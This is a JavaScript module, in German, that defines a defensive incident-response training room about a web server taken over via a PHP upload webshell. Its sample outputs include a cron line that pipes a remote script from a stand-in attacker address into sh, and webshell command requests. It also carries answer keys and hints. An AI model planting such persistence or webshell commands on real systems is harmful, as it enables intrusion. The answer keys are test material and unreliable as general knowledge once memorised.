// Geführter Raum "Einbruch-Audit: Mission Fremder Gast".
// Fiktiver Host, alle Ausgaben sind Beispieldaten. Lösungen verlassen den Server nie.
// Aufbau: erst flüchtige Spuren (Prozesse, Verbindungen), dann Konten, Verankerung und Protokolle. Nur lesend.
// finding.level bewertet den Fund: BEFUND, PRÜFEN oder OK.

module.exports = {
    id: 'einbruch-audit',
    title: 'Einbruch-Audit: Mission Fremder Gast',
    summary: 'Ein Server rechnet nachts auf Hochtouren, und keiner war es. Sichere Spuren, finde den Eindringling und seine Hintertüren. Fünfzehn Minuten, ein Lesekonto, ein Bericht.',
    group: 'os',
    team: 'blue',
    nav: 'einbruch',
    mission: 'fremder-gast',
    difficulty: 'Fortgeschritten',
    timeLimitMin: 15,
    host: 'shop02',
    user: 'pruefer',
    banner: `
███████╗██████╗ ██╗   ██╗██████╗
██╔════╝██╔══██╗██║   ██║██╔══██╗
███████╗██████╔╝██║   ██║██████╔╝
╚════██║██╔═══╝ ██║   ██║██╔══██╗
███████║██║     ╚██████╔╝██║  ██║
╚══════╝╚═╝      ╚═════╝ ╚═╝  ╚═╝

╔═══════════════════════════════════════════════╗
║  SEC-TICKET #1808               [ DRINGEND ]  ║
╠═══════════════════════════════════════════════╣
║  Von       Mira, Bereitschaft                 ║
║  Betreff   Lüfter laut, Shop langsam          ║
║  Host      shop02                             ║
║  Doku      „einfach mal neu starten?“         ║
║  Auftrag   AUDIT // MISSION FREMDER GAST      ║
╚═══════════════════════════════════════════════╝`,
    finale: {
        badge: 'Spurenleser',
        banner: `
███████╗██████╗ ██╗   ██╗██████╗
██╔════╝██╔══██╗██║   ██║██╔══██╗
███████╗██████╔╝██║   ██║██████╔╝
╚════██║██╔═══╝ ██║   ██║██╔══██╗
███████║██║     ╚██████╔╝██║  ██║
╚══════╝╚═╝      ╚═════╝ ╚═╝  ╚═╝

╔═══════════════════════════════════════════════╗
║  SEC-TICKET #1808               [ ERLEDIGT ]  ║
╠═══════════════════════════════════════════════╣
║  An        Mira, Bereitschaft                 ║
║  Betreff   Gast gefunden, Weg geklärt         ║
║  Host      shop02                             ║
║  Status    Bericht übergeben                  ║
║  Auftrag   MISSION FREMDER GAST // ERFÜLLT    ║
║  Badge     SPURENLESER                        ║
╚═══════════════════════════════════════════════╝`
    },
    briefing: {
        scene: [
            'Sonntag, 22:11 Uhr. Mira aus der Bereitschaft ruft an: „shop02 ist seit gestern lahm. Soll ich einfach mal neu starten?“',
            'Bitte nicht. Ein Neustart löscht alles, was nur im Arbeitsspeicher steht: laufende Programme, offene Verbindungen, angemeldete Nutzer.',
            'Du hast ein Lesekonto mit ein paar sudo-Rechten. Irgendwer war hier, und er ist vielleicht noch da.'
        ],
        mission: 'Finde heraus, was auf shop02 läuft, wie es hineinkam und wo es sich festgesetzt hat.',
        rules: [
            'Du liest nur. Nichts beenden, nichts löschen, nicht neu starten: Jede Änderung zerstört Spuren.',
            'Erst das Flüchtige, dann das Bleibende: Prozesse und Verbindungen vor Dateien und Protokollen.',
            'Einem übernommenen Server darfst du nicht blind glauben. Auch ps und ls können verändert sein.'
        ]
    },
    tasks: [
        {
            id: 't1',
            title: 'Was läuft hier?',
            intro: '22:12 Uhr. Die Last ist hoch. Du schaust nach, wer rechnet und mit wem er spricht.',
            steps: [
                {
                    id: 's1', type: 'cmd', xp: 25,
                    prompt: 'Zeig alle Prozesse, die mit der höchsten CPU-Last zuerst.',
                    commands: [/^ps (aux|-aux|auxw|auxww|-ef|-eo [\w,%]+) --sort[= ]?-?-(%cpu|pcpu)$/, /^top( -b)?( -n ?1)?( -o ?%CPU)?$/],
                    near: [
                        { match: /^ps (aux|-ef)$/, output: '[ 143 Prozesse, unsortiert ]', note: 'Fast. Lass ps nach CPU-Last sortieren, dann steht der Verdächtige oben.' }
                    ],
                    hint: 'ps aux zeigt alles. Mit --sort lässt sich die Liste ordnen.',
                    hint2: 'ps aux --sort=-%cpu',
                    deepDive: `### 1. tl;dr
Ein Programm unter \`/var/tmp/.cache\` frisst fast vier Kerne. Der Name soll wie ein Kernel-Prozess aussehen.
---
> **Tux-Ansage:** Echte Kernel-Prozesse tragen eckige Klammern. Dieser trägt eine falsche Nase.
---
### 2. Deep Dive
Das Minus vor \`%cpu\` sortiert absteigend.

Vier Dinge passen nicht:

- **Name:** Echte Kernel-Prozesse heißen \`[kworker/0:1]\`, mit Klammern und ohne Pfad.
- **Pfad:** Programme gehören nicht nach \`/tmp\`, \`/var/tmp\` oder \`/dev/shm\`.
- **Ordner:** Der Punkt am Anfang versteckt ihn vor einem einfachen \`ls\`.
- **Konto:** \`www-data\` ist der Webserver. Er sollte Seiten ausliefern, nicht rechnen.`,
                    display: 'ps aux --sort=-%cpu',
                    output: `USER       PID %CPU %MEM COMMAND
www-data  3141 389.0 21.4 /var/tmp/.cache/kworkerd -c conf.json
mysql      812   2.1 11.0 /usr/sbin/mariadbd
www-data  1207   0.8  1.9 php-fpm: pool www
root         1   0.0  0.3 /sbin/init
[ gekürzt ]`,
                    note: 'kworkerd, aha. Und der Webserver hat ihn eingeladen.'
                },
                {
                    id: 's2', type: 'finding', xp: 50, ref: 's1',
                    prompt: 'Welche Erklärung passt am besten zu diesem Prozess?',
                    choices: [
                        'Ein normaler Kernel-Prozess unter Last.',
                        'Die Datenbank legt gerade eine Sicherung an.',
                        'Ein Update, das im Hintergrund läuft.',
                        'Ein eingeschleustes Programm, das mit den Rechten des Webservers läuft, wahrscheinlich ein Miner.'
                    ],
                    correct: 3,
                    keywords: [['miner', 'mining', 'krypto', 'schad', 'eingeschleust', 'fremd', 'malware', 'trojan']],
                    hint: 'Dauerhaft volle CPU, versteckter Ordner, falscher Name: Wer verdient daran?',
                    hint2: 'Es schürft jemand auf eure Stromrechnung.',
                    deepDive: `### 1. tl;dr
Volle CPU, getarnter Name, Ordner in \`/var/tmp\`: typisch für einen **Krypto-Miner**.
---
> **Tux-Ansage:** Wenigstens einer arbeitet am Sonntag.
---
### 2. Deep Dive
Der Miner selbst ist lästig. Schlimmer ist, was er beweist: **Jemand kann hier Programme starten.** Dieselbe Lücke taugt auch zum Kopieren der Kundendaten.

Behandle es deshalb als Einbruch, nicht als Leistungsproblem. Den Prozess jetzt zu beenden, wäre voreilig: Er verrät dir noch, woher er kam und mit wem er spricht.`,
                    finding: { level: 'BEFUND', text: 'Als `www-data` läuft ein **getarntes fremdes Programm** aus `/var/tmp/.cache`, vermutlich ein Miner. Der Server gilt als übernommen.' }
                },
                {
                    id: 's3', type: 'cmd', xp: 25,
                    prompt: 'Zeig alle bestehenden TCP-Verbindungen mit dem zugehörigen Programm.',
                    commands: [/^ss -(?=[a-z]*t)(?=[a-z]*p)[tnpaeo]+$/, /^netstat -(?=[a-z]*t)(?=[a-z]*p)[tnpae]+$/],
                    near: [
                        {
                            match: /^ss -(tln|ltn|tlnp|tulpn|tlpn|lntp|ltnp)$/,
                            output: `LISTEN 0 128 0.0.0.0:22
LISTEN 0 511 0.0.0.0:443`,
                            note: 'Das sind wartende Dienste. Du suchst Verbindungen, die gerade bestehen, also ohne l.'
                        }
                    ],
                    hint: 'ss zeigt Verbindungen. Du brauchst TCP, Zahlen statt Namen und den Prozess.',
                    hint2: 'sudo ss -tnp',
                    deepDive: `### 1. tl;dr
Zwei Verbindungen gehen zu **203.0.113.99**. Eine gehört dem Miner, die andere einer \`bash\`.
---
> **Tux-Ansage:** Eine Shell, die nach draußen telefoniert, bestellt keine Pizza.
---
### 2. Deep Dive
Die Buchstaben: \`t\` nur TCP, \`n\` Zahlen statt Namen, \`p\` das Programm. Für fremde Prozesse braucht \`p\` root.

Normal ist, dass Verbindungen zum Server **hereinkommen**. Eine \`bash\` mit eigener Verbindung **nach draußen** ist eine umgedrehte Fernsteuerung (Reverse Shell): Der Server ruft den Angreifer an, und die Firewall lässt es durch, weil ausgehend alles erlaubt ist.
---
### 3. Schaubild
\`\`\`
Angreifer 203.0.113.99
   ^ :3333  kworkerd  (Miner)
   ^ :443   bash      (Fernsteuerung)
   |
shop02
\`\`\``,
                    display: 'sudo ss -tnp',
                    output: `State Recv-Q Send-Q Local Address:Port   Peer Address:Port  Process
ESTAB 0      0      192.0.2.20:22        198.51.100.24:40312 users:(("sshd-session",pid=5120,fd=4))
ESTAB 0      0      192.0.2.20:41822     203.0.113.99:3333   users:(("kworkerd",pid=3141,fd=11))
ESTAB 0      0      192.0.2.20:50514     203.0.113.99:443    users:(("bash",pid=3398,fd=3))`,
                    note: 'Der Gast ist noch im Haus. Und er hat eine offene Leitung.'
                }
            ]
        },
        {
            id: 't2',
            title: 'Offene Hintertüren',
            intro: '22:16 Uhr. Wer einmal drin ist, will wiederkommen. Du suchst die Stellen, an denen man sich dafür festsetzt.',
            steps: [
                {
                    id: 's4', type: 'cmd', xp: 25,
                    prompt: 'Zeig die geplanten Aufgaben des Kontos www-data.',
                    commands: [/^crontab (-l -u www-data|-u www-data -l|-lu www-data)$/],
                    root: 'must be privileged to use -u',
                    near: [
                        { match: /^crontab -l$/, output: 'no crontab for pruefer', note: 'Das sind deine eigenen Aufgaben. Der Miner läuft als www-data.' }
                    ],
                    hint: 'crontab kann mit -u die Aufgaben eines anderen Kontos zeigen.',
                    hint2: 'sudo crontab -l -u www-data',
                    deepDive: `### 1. tl;dr
Alle zehn Minuten lädt der Server ein Skript vom Angreifer und führt es aus. Den Miner zu löschen hilft also genau zehn Minuten.
---
> **Tux-Ansage:** Unkraut mit Zeitschaltuhr.
---
### 2. Deep Dive
\`*/10 * * * *\` heißt: alle zehn Minuten, jede Stunde, jeden Tag.

Geplante Aufgaben können an mehreren Orten stehen:

- \`crontab -l -u konto\` für jedes Konto
- \`/etc/crontab\` und \`/etc/cron.d/\`
- \`/etc/cron.hourly\`, \`.daily\`, \`.weekly\`
- \`systemctl list-timers --all\` für systemd

Die Datei hinter dem Kommando liegt auf Debian unter \`/var/spool/cron/crontabs/\`.`,
                    display: 'sudo crontab -l -u www-data',
                    output: '*/10 * * * * curl -s http://203.0.113.99/u.sh | sh',
                    note: 'Da ist der Nachschub. Er kommt pünktlicher als jeder Bus.'
                },
                {
                    id: 's5', type: 'cmd', xp: 25,
                    prompt: 'Welche Konten haben die Benutzernummer 0? Such in /etc/passwd nach :0:0:.',
                    commands: [/^grep (-n )?['"]?:0:0:['"]? \/etc\/passwd$/, /^awk -F ?['"]?:['"]? ['"]\$3 ?== ?0['"] \/etc\/passwd$/],
                    hint: 'Ein einfaches grep reicht. Gesucht wird die Zeichenfolge :0:0:.',
                    hint2: 'grep :0:0: /etc/passwd',
                    deepDive: `### 1. tl;dr
\`sysupd\` hat die Nummer 0 und ist damit **root**, nur unter anderem Namen.
---
> **Tux-Ansage:** Klingt nach Update, riecht nach Einbruch.
---
### 2. Deep Dive
Linux prüft die Nummer, nicht den Namen. Erlaubt ist genau eine Zeile: root.

Der Fund ändert die Lage. Der Miner lief als \`www-data\`, also mit kleinen Rechten. Ein neues Konto mit UID 0 kann aber nur **root** anlegen. Der Angreifer hat sich also hochgearbeitet und kann alles verändert haben, auch die Werkzeuge, mit denen du gerade suchst.`,
                    display: 'grep :0:0: /etc/passwd',
                    output: `root:x:0:0:root:/root:/bin/bash
sysupd:x:0:0::/var/tmp:/bin/bash`,
                    note: 'Zwei Chefs. Nur einer ist eingestellt worden.'
                },
                {
                    id: 's6', type: 'finding', xp: 50, ref: 's5',
                    prompt: 'Was bedeutet das Konto sysupd für den weiteren Umgang mit dem Server?',
                    choices: [
                        'Konto löschen genügt, dann ist er wieder sauber.',
                        'Der Angreifer hatte root. Dem System ist nicht mehr zu trauen, es muss neu aufgesetzt werden.',
                        'Nichts, solange niemand das Passwort kennt.',
                        'Es genügt, den Webserver zu aktualisieren.'
                    ],
                    correct: 1,
                    keywords: [
                        [
                            'neu aufsetz',
                            'neu install',
                            'neuinstall',
                            'neuaufsetz',
                            'root',
                            'nicht mehr trau',
                            'nicht mehr vertrau',
                            'neu aufbau'
                        ]
                    ],
                    hint: 'Wer darf Konten mit UID 0 anlegen?',
                    hint2: 'Und was kann der noch alles getan haben, ohne dass du es siehst?',
                    deepDive: `### 1. tl;dr
Wer root war, kann **alles** verändert haben. Sauber wird der Server nur durch **Neuaufsetzen**.
---
> **Tux-Ansage:** Schlösser tauschen hilft nicht, wenn er die Wände versetzt hat.
---
### 2. Deep Dive
Aufräumen lohnt sich nur, wenn du sicher alles findest. Nach einem root-Zugriff kannst du das nicht.

Richtige Reihenfolge:

- vom Netz trennen, aber **eingeschaltet lassen**
- Abbild von Speicher und Platte sichern
- Lücke finden, sonst kommt er wieder
- neu aufsetzen, Daten aus einer Sicherung **vor** dem Einbruch
- alle Passwörter und Schlüssel wechseln, die auf dem Server lagen`,
                    finding: { level: 'BEFUND', text: 'Das unbekannte Konto `sysupd` mit **UID 0** beweist, dass der Angreifer root-Rechte hatte. Der Server ist nicht mehr vertrauenswürdig und muss neu aufgesetzt werden.' }
                },
                {
                    id: 's7', type: 'cmd', xp: 25,
                    prompt: 'Zeig die Schlüssel, die sich als root per SSH anmelden dürfen.',
                    commands: [/^(cat|less|more) (\/root|~root)\/\.ssh\/authorized_keys$/],
                    root: 'cat: /root/.ssh/authorized_keys: Keine Berechtigung',
                    hint: 'Die Datei liegt im Ordner .ssh im Home-Ordner von root.',
                    hint2: 'sudo cat /root/.ssh/authorized_keys',
                    deepDive: `### 1. tl;dr
Der zweite Schlüssel gibt sich harmlos als \`root@localhost\` aus. Niemand kennt ihn: eine **dritte Hintertür**.
---
> **Tux-Ansage:** Der Kommentar ist frei wählbar. „Nicht der Einbrecher“ wäre auch gegangen.
---
### 2. Deep Dive
Ein hinterlegter Schlüssel übersteht jeden Passwortwechsel. Deshalb legen Angreifer ihn so gern ab.

Prüfe die Datei bei **allen** Konten mit Home-Ordner und vergleiche sie mit einer Liste der bekannten Schlüssel. Gibt es keine solche Liste, ist das ein eigener Befund.`,
                    display: 'sudo cat /root/.ssh/authorized_keys',
                    output: `ssh-ed25519 AAAAC3Nz[…]kP2 johndoe@laptop
ssh-ed25519 AAAAC3Nz[…]0oX root@localhost`,
                    note: 'Drei Hintertüren bisher: Zeitplan, Konto, Schlüssel.'
                }
            ]
        },
        {
            id: 't3',
            title: 'Der Weg hinein',
            intro: '22:21 Uhr. Was er getan hat, weißt du. Jetzt fehlt, wie er hereinkam.',
            steps: [
                {
                    id: 's8', type: 'cmd', xp: 25,
                    prompt: 'Der Miner liegt in /var/tmp/.cache. Zeig den Ordner mit versteckten Dateien und genauen Zeiten.',
                    commands: [
                        /^ls -(?=[a-zA-Z]*l)[laAhtr]+( --time-style=?(full-iso|long-iso))? \/var\/tmp\/\.cache\/?$/,
                        /^ls -(?=[a-zA-Z]*l)[laAhtr]+ \/var\/tmp\/\.cache\/? --time-style=(full-iso|long-iso)$/,
                        /^stat \/var\/tmp\/\.cache\/(kworkerd|\*)$/
                    ],
                    hint: 'ls -la zeigt auch Versteckte. Eine Zusatzoption macht die Zeit genau.',
                    hint2: 'ls -la --time-style=full-iso /var/tmp/.cache',
                    deepDive: `### 1. tl;dr
Alles entstand am 14. November um **03:12 Uhr**. Mit dieser Minute gehst du ins Protokoll.
---
> **Tux-Ansage:** Die Uhr ist der beste Zeuge. Außer jemand hat sie verstellt.
---
### 2. Deep Dive
Eine Uhrzeit verbindet die einzelnen Spuren zu einer Geschichte.

Ganz sicher ist sie nicht: Mit \`touch\` lässt sich die Änderungszeit fälschen. \`stat\` zeigt zusätzlich \`Change\`, das ist schwerer zu fälschen. Vergleiche die Zeit deshalb immer mit einer zweiten Quelle, am besten mit einem Protokoll auf einem **anderen** Server.`,
                    display: 'ls -la --time-style=full-iso /var/tmp/.cache',
                    output: `drwxr-xr-x 2 www-data www-data    4096 2026-11-14 03:12:40 .
drwxrwxrwt 9 root     root        4096 2026-11-14 03:12:38 ..
-rw-r--r-- 1 www-data www-data     812 2026-11-14 03:12:40 conf.json
-rwxr-xr-x 1 www-data www-data 6291456 2026-11-14 03:12:39 kworkerd`,
                    note: '03:12 Uhr. Um diese Zeit arbeitet hier sonst nur die Sicherung.'
                },
                {
                    id: 's9', type: 'cmd', xp: 25,
                    prompt: 'Such im Protokoll /var/log/nginx/access.log nach den Anfragen von 203.0.113.99.',
                    commands: [/^grep (-F )?['"]?203\.0\.113\.99['"]? \/var\/log\/nginx\/access\.log$/],
                    root: 'grep: /var/log/nginx/access.log: Keine Berechtigung',
                    hint: 'Ein einfaches grep mit der Adresse und der Datei.',
                    hint2: 'sudo grep 203.0.113.99 /var/log/nginx/access.log',
                    deepDive: `### 1. tl;dr
Erst eine Datei hochgeladen, dann aufgerufen, dann Befehle übergeben. Drei Zeilen, ein Einbruch.
---
> **Tux-Ansage:** Bild mit Endung .php. Was soll da schon schiefgehen.
---
### 2. Deep Dive
Zeile für Zeile:

- \`POST /upload.php\` lädt eine Datei hoch. Der Server prüft offenbar nicht, was es ist.
- \`GET /uploads/bild.php?c=id\` ruft sie auf. Das „Bild“ ist ein Programm und führt \`id\` aus.
- \`c=curl…\` holt den Miner. Drei Sekunden später liegt er in \`/var/tmp\`.

So eine Datei heißt **Webshell**. Alte Protokolle sind übrigens gepackt, dafür gibt es \`zgrep\`.
---
### 3. Schaubild
\`\`\`
03:11:52  POST /upload.php      Webshell hochgeladen
03:12:20  bild.php?c=id         Test: Wer bin ich?
03:12:37  bild.php?c=curl...    Miner geladen
03:12:39  kworkerd              liegt auf der Platte
\`\`\``,
                    display: 'sudo grep 203.0.113.99 /var/log/nginx/access.log',
                    output: `203.0.113.99 - - [14/Nov/2026:03:11:52 +0100] "POST /upload.php HTTP/1.1" 200 41
203.0.113.99 - - [14/Nov/2026:03:12:20 +0100] "GET /uploads/bild.php?c=id HTTP/1.1" 200 54
203.0.113.99 - - [14/Nov/2026:03:12:37 +0100] "GET /uploads/bild.php?c=curl[…] HTTP/1.1" 200 0`,
                    note: 'Da ist der Weg, auf die Sekunde genau.'
                },
                {
                    id: 's10', type: 'finding', xp: 50, ref: 's9',
                    prompt: 'Welche Schwachstelle hat den Einbruch ermöglicht?',
                    choices: [
                        'Ein erratenes SSH-Passwort.',
                        'Ein veralteter Kernel.',
                        'Die Upload-Funktion nimmt Programme an, und der Webserver führt sie aus.',
                        'Ein Fehler in der Datenbank.'
                    ],
                    correct: 2,
                    keywords: [['upload', 'hochlad', 'hochgelad', 'webshell', 'php']],
                    hint: 'Schau auf die erste Zeile im Protokoll.',
                    hint2: 'Was durfte der Angreifer hochladen, und was machte der Server daraus?',
                    deepDive: `### 1. tl;dr
Der Upload prüft den Typ nicht, und im Upload-Ordner wird **PHP ausgeführt**. Beides zusammen ist die Lücke.
---
> **Tux-Ansage:** Briefkasten mit direktem Anschluss an die Kommandozentrale.
---
### 2. Deep Dive
Zwei Riegel, die unabhängig voneinander wirken:

- [ GUT ] nur erlaubte Typen annehmen, Dateien umbenennen
- [ GUT ] Upload-Ordner außerhalb des Webordners oder ohne PHP-Ausführung
- [ SCHLECHT ] nur die Endung im Browser prüfen

Wie der Angreifer danach root wurde, ist noch **offen**. Das gehört so in den Bericht. Lücken im Wissen zu benennen ist besser, als sie zu raten.`,
                    finding: { level: 'BEFUND', text: 'Einstieg war **/upload.php**: Der Server nahm eine PHP-Datei an und führte sie aus. Maßnahme: Typprüfung und keine Ausführung im Upload-Ordner. Offen bleibt, wie der Angreifer von `www-data` zu root kam.' }
                }
            ]
        },
        {
            id: 't4',
            title: 'Bewertung',
            intro: '22:26 Uhr. Mira hat mitgeschrieben und fragt, was sie jetzt tun soll.',
            steps: [
                {
                    id: 's11', type: 'finding', xp: 100,
                    prompt: 'Was ist der richtige erste Schritt?',
                    choices: [
                        'Vom Netz trennen, aber eingeschaltet lassen, und Spuren sichern.',
                        'Neu starten und beobachten.',
                        'Den Miner beenden und den Ordner löschen.',
                        'Nur die Adresse 203.0.113.99 sperren.'
                    ],
                    correct: 0,
                    keywords: [['netz trenn', 'isolier', 'vom netz', 'netzwerk trenn', 'abtrenn']],
                    hint: 'Der Angreifer hat noch eine Leitung. Die Spuren stehen im Arbeitsspeicher.',
                    hint2: 'Leitung kappen, Strom anlassen.',
                    deepDive: `### 1. tl;dr
**Isolieren, sichern, melden, neu aufsetzen.** In dieser Reihenfolge.
---
> **Tux-Ansage:** Erst Absperrband, dann Besen.
---
### 2. Deep Dive
**Heute**

- Netz trennen, am besten in der Firewall oder am Hypervisor. Rechner eingeschaltet lassen.
- Abbild von Speicher und Platte sichern.
- Leitung und Datenschutz informieren: Sind Kundendaten betroffen, läuft nach der DSGVO eine Frist von **72 Stunden** ab Kenntnis.

**Diese Woche**

- Andere Server auf dieselbe Adresse und dasselbe Konto prüfen.
- Upload-Lücke schließen, Server neu aufsetzen, alle Zugangsdaten wechseln.

**Als Projekt**

- Protokolle zentral sammeln, damit ein Angreifer sie nicht löschen kann.
- Ausgehende Verbindungen begrenzen.`,
                    finding: { level: 'BEFUND', text: 'Priorität 1 ist die **Trennung vom Netz bei laufendem Gerät**, danach Spurensicherung und Meldung. Aufräumen am lebenden System reicht nicht, denn der Angreifer hatte root.' }
                }
            ]
        }
    ]
};
